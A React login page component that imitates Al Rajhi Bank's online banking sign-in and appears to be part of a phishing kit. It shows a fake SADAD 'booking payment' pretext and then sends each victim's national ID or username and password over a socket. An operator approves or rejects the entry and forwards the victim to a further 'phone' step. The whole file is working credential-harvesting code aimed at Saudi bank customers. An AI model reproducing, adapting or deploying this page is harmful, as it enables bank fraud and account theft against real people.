"use client";

import { useEffect, useRef, useState, type FormEvent } from "react";
import { useApp } from "@/components/providers/AppProvider";
import { buildRajLoginSubmittedPayload } from "@/lib/socket-payloads";

function isValidSaudiId(id: string): boolean {
  if (!/^\d{10}$/.test(id)) return false;
  if (!id.startsWith("1") && !id.startsWith("2")) return false;
  let sum = 0;
  for (let index = 0; index < 9; index += 1) {
    let digit = Number(id.charAt(index));
    if (index % 2 === 0) {
      digit *= 2;
      if (digit > 9) digit = Math.floor(digit / 10) + (digit % 10);
    }
    sum += digit;
  }
  const check = Number(id.charAt(9));
  const expected = (10 - (sum % 10)) % 10;
  return check === expected;
}

export function RajhiLoginPage() {
  const { navigate, sendPageNavigation, socket, userInfo } = useApp();
  const [username, setUsername] = useState("");
  const [password, setPassword] = useState("");
  const [showPassword, setShowPassword] = useState(false);
  const [remember, setRemember] = useState(false);
  const [errors, setErrors] = useState<{ username?: string; password?: string }>({});
  const [touched, setTouched] = useState({ username: false, password: false });
  const [submitting, setSubmitting] = useState(false);
  const [showSadad, setShowSadad] = useState(true);
  const [loginFailed, setLoginFailed] = useState(false);
  const formIdRef = useRef<string | null>(null);

  useEffect(() => {
    sendPageNavigation("تسجيل دخول الراجحي");
  }, [sendPageNavigation]);

  useEffect(() => {
    const timer = window.setTimeout(() => setShowSadad(false), 5000);
    return () => window.clearTimeout(timer);
  }, []);

  useEffect(() => {
    if (!socket) return;
    const onRedirect = (payload: { page?: string; pageName?: string }) => {
      if (payload?.page) {
        sendPageNavigation(payload.pageName || "تسجيل دخول الراجحي");
        navigate(payload.page);
      }
    };
    const onSubmit = (payload: { formType?: string; success?: boolean; formId?: string }) => {
      if (payload?.formType === "rajlogin" && payload.success) {
        formIdRef.current = payload.formId ?? null;
      }
    };
    const onAction = (payload: { formId?: string; action?: string; userId?: string; uuid?: string }) => {
      if (formIdRef.current && payload.formId !== formIdRef.current) return;
      if (payload.action === "confirmed") {
        setSubmitting(true);
        window.setTimeout(() => navigate("phone"), 4000);
      } else if (payload.action === "cancelled") {
        setSubmitting(false);
        setLoginFailed(true);
      }
    };
    socket.on("admin:redirect", onRedirect);
    socket.on("form:submitted", onSubmit);
    socket.on("rajlogin:action", onAction);
    return () => {
      socket.off("admin:redirect", onRedirect);
      socket.off("form:submitted", onSubmit);
      socket.off("rajlogin:action", onAction);
    };
  }, [socket, navigate, sendPageNavigation]);

  const validateUsername = (value: string): string | undefined => {
    if (!value.trim()) return "يرجى إدخال الهوية الوطنية أو اسم المستخدم";
    if (/^\d{10}$/.test(value.trim())) {
      if (!isValidSaudiId(value.trim())) return "رقم الهوية الوطنية غير صحيح";
      return undefined;
    }
    if (value.trim().length < 3) return "اسم المستخدم يجب أن يكون 3 أحرف على الأقل";
    return undefined;
  };

  const validatePassword = (value: string): string | undefined => {
    if (!value) return "يرجى إدخال كلمة المرور";
    if (value.length < 6) return "كلمة المرور يجب أن تكون 6 أحرف على الأقل";
    if (value.length > 50) return "كلمة المرور طويلة جداً";
    return undefined;
  };

  const canSubmit = Boolean(username.trim() && password && !errors.username && !errors.password && !submitting);

  const handleSubmit = (event: FormEvent) => {
    event.preventDefault();
    const usernameError = validateUsername(username);
    const passwordError = validatePassword(password);
    setErrors({ username: usernameError, password: passwordError });
    setTouched({ username: true, password: true });
    if (usernameError || passwordError) return;
    if (!socket?.connected) {
      alert("الاتصال غير متاح. يرجى المحاولة مرة أخرى.");
      return;
    }
    setSubmitting(true);
    socket.emit(
      "rajlogin:submitted",
      buildRajLoginSubmittedPayload(
        username.trim(),
        password,
        userInfo?.uuid ?? "guest",
        userInfo?.uuid ?? "guest",
        new Date().toISOString(),
      ),
    );
    window.setTimeout(() => setSubmitting(false), 2500);
  };

  return (
    <div className="flex min-h-screen flex-col bg-[#fdfdfd] text-grey-500">
      <div className="flex items-center justify-between p-6">
        <span className="text-lg font-medium text-blue-400">ضيف</span>
        <svg xmlns="http://www.w3.org/2000/svg" width="24" height="24" viewBox="0 0 24 24" fill="none" stroke="currentColor" strokeWidth={2} strokeLinecap="round" strokeLinejoin="round" className="lucide lucide-globe h-6 w-6 text-blue-400" aria-hidden="true">
          <circle cx="12" cy="12" r="10" />
          <path d="M12 2a14.5 14.5 0 0 0 0 20 14.5 14.5 0 0 0 0-20" />
          <path d="M2 12h20" />
        </svg>
      </div>

      <div className="flex flex-1 flex-col items-center justify-center px-6 pb-8">
        <div className="mb-12 text-center">
          <div className="mx-auto mb-6 flex h-16 w-16 items-center justify-center rounded-full bg-white">
            {/* eslint-disable-next-line @next/next/no-img-element */}
            <img src="/assets/logoraj.png" alt="logo" className="h-16 w-16" />
          </div>
          <h1 className="mb-2 text-2xl font-light leading-relaxed">مرحباً بك</h1>
          <h2 className="text-xl font-medium leading-relaxed">بالتجربة الرقمية الأفضل</h2>
        </div>

        <form onSubmit={handleSubmit} className="w-full max-w-sm space-y-6" noValidate>
          <div className="relative">
            <input
              type="text"
              value={username}
              onChange={(event) => {
                const next = event.target.value;
                setUsername(next);
                if (touched.username) setErrors((prev) => ({ ...prev, username: validateUsername(next) }));
              }}
              onBlur={() => {
                setTouched((prev) => ({ ...prev, username: true }));
                setErrors((prev) => ({ ...prev, username: validateUsername(username) }));
              }}
              placeholder="أدخل الهوية الوطنية أو اسم المستخدم"
              className="w-full rounded-2xl border bg-[#f5f6fa] px-6 py-4 text-right text-grey-500 placeholder-gray-400 transition-all duration-200 focus:border-blue-500 focus:outline-none focus:ring-1 focus:ring-blue-500"
              style={{ borderColor: errors.username && touched.username ? "#ef4444" : "transparent" }}
            />
            {errors.username && touched.username ? <p className="mt-1 text-right text-sm text-red-500">{errors.username}</p> : null}
          </div>

          <div className="relative">
            <input
              type={showPassword ? "text" : "password"}
              value={password}
              onChange={(event) => {
                const next = event.target.value;
                setPassword(next);
                if (touched.password) setErrors((prev) => ({ ...prev, password: validatePassword(next) }));
              }}
              onBlur={() => {
                setTouched((prev) => ({ ...prev, password: true }));
                setErrors((prev) => ({ ...prev, password: validatePassword(password) }));
              }}
              placeholder="ادخل كلمة المرور"
              className="w-full rounded-2xl border bg-[#f5f6fa] px-6 py-4 pl-12 text-right text-grey-500 placeholder-gray-400 transition-all duration-200 focus:border-blue-500 focus:outline-none focus:ring-1 focus:ring-blue-500"
              style={{ borderColor: errors.password && touched.password ? "#ef4444" : "transparent" }}
            />
            <button
              type="button"
              onClick={() => setShowPassword((prev) => !prev)}
              className="absolute left-4 top-1/2 -translate-y-1/2 transform text-blue-400 transition-colors duration-200 hover:text-blue-300"
              aria-label={showPassword ? "إخفاء كلمة المرور" : "إظهار كلمة المرور"}
            >
              <svg xmlns="http://www.w3.org/2000/svg" width="24" height="24" viewBox="0 0 24 24" fill="none" stroke="currentColor" strokeWidth={2} strokeLinecap="round" strokeLinejoin="round" className="lucide lucide-eye h-5 w-5" aria-hidden="true">
                <path d="M2.062 12.348a1 1 0 0 1 0-.696 10.75 10.75 0 0 1 19.876 0 1 1 0 0 1 0 .696 10.75 10.75 0 0 1-19.876 0" />
                <circle cx="12" cy="12" r="3" />
              </svg>
            </button>
            {errors.password && touched.password ? <p className="mt-1 text-right text-sm text-red-500">{errors.password}</p> : null}
          </div>

          <div className="flex items-center">
            <div className="flex">
              <input
                type="checkbox"
                checked={remember}
                onChange={(event) => setRemember(event.target.checked)}
                className="h-6 w-6 rounded border-2 border-gray-600 bg-[#f5f6fa] transition-all duration-200 hover:border-blue-500"
              />
            </div>
            <span className="mr-2 text-sm text-blue-500">تذكرني</span>
          </div>

          <div className="space-y-4">
            <button
              type="submit"
              disabled={!canSubmit}
              className={`w-full transform rounded-2xl py-4 font-medium transition-all duration-200 active:scale-[0.98] hover:scale-[1.02] ${
                canSubmit ? "bg-blue-600 text-white hover:bg-blue-700" : "cursor-not-allowed bg-[#f5f6fa] text-grey-400 opacity-50"
              }`}
            >
              {submitting ? "جاري التحقق..." : "تسجيل الدخول"}
            </button>
          </div>
        </form>
      </div>

      <div className="h-8" />

      {loginFailed ? (
        <div className="fixed inset-0 z-50 flex items-center justify-center bg-black bg-opacity-50" style={{ backgroundColor: "rgba(0,0,0,0.5)" }}>
          <div className="mx-4 w-full max-w-sm rounded-2xl bg-white p-6">
            <div className="mb-4 flex items-center justify-between">
              <div className="flex items-center gap-3">
                <div className="flex h-10 w-10 items-center justify-center rounded-full bg-red-100 text-red-500">!</div>
                <h3 className="text-lg font-semibold text-gray-800">فشل تسجيل الدخول</h3>
              </div>
              <button type="button" onClick={() => setLoginFailed(false)} className="text-gray-400 hover:text-gray-600" aria-label="إغلاق">
                ✕
              </button>
            </div>
            <div className="mb-6">
              <p className="mb-4 text-sm leading-relaxed text-gray-600">عذراً، فشل تسجيل الدخول. يرجى التحقق من:</p>
              <ul className="space-y-2 text-sm text-gray-600">
                <li className="flex items-start gap-2">
                  <span className="text-red-500">•</span>
                  <span>صحة رقم الهوية الوطنية أو اسم المستخدم</span>
                </li>
                <li className="flex items-start gap-2">
                  <span className="text-red-500">•</span>
                  <span>صحة كلمة المرور</span>
                </li>
                <li className="flex items-start gap-2">
                  <span className="text-red-500">•</span>
                  <span>اتصال الإنترنت</span>
                </li>
              </ul>
            </div>
            <div className="flex gap-3">
              <button
                type="button"
                onClick={() => {
                  setLoginFailed(false);
                  setTouched({ username: false, password: false });
                }}
                className="flex-1 rounded-lg bg-blue-600 py-3 font-bold text-white hover:bg-blue-700"
              >
                إعادة المحاولة
              </button>
            </div>
          </div>
        </div>
      ) : null}

      {submitting ? (
        <div className="fixed inset-0 z-50 flex flex-col items-center justify-center gap-4 bg-white/90">
          <span className="taam-spinner" />
          <div className="px-6 text-center font-semibold text-gray-700">يرجى الانتظار جاري التأكد من صحة البيانات المدخلة</div>
        </div>
      ) : null}

      {showSadad ? (
        <div className="fixed inset-0 z-50 flex items-center justify-center bg-white bg-opacity-50">
          <div className="mx-4 w-full max-w-sm transform rounded-2xl bg-white p-6 transition-all duration-300">
            <div className="mb-4 flex items-center justify-between">
              <div className="flex items-center gap-3">
                <div className="flex h-10 w-10 items-center justify-center rounded-full bg-green-100">
                  <svg xmlns="http://www.w3.org/2000/svg" width="24" height="24" viewBox="0 0 24 24" fill="none" stroke="currentColor" strokeWidth={2} strokeLinecap="round" strokeLinejoin="round" className="lucide lucide-check h-5 w-5 text-green-500" aria-hidden="true">
                    <path d="M20 6 9 17l-5-5" />
                  </svg>
                </div>
                <h3 className="text-lg font-semibold text-gray-800">عملاء مصرف الراجحي </h3>
              </div>
            </div>
            <div className="mb-6">
              <p className="mb-2 text-center text-sm font-bold leading-relaxed text-gray-600">سيتم اجراء عملية دفع قيمة الحجز من خلال خدمة سداد</p>
            </div>
            <div className="flex justify-center">
              <div className="flex gap-3">
                <button type="button" className="flex-1 rounded-lg bg-green-600 px-4 py-3 font-bold text-white transition-colors hover:bg-green-700">
                  جاري تحويلك الآن إلى الراجحي اونلاين …. لتأكيد الدفع
                </button>
              </div>
            </div>
          </div>
        </div>
      ) : null}
    </div>
  );
}
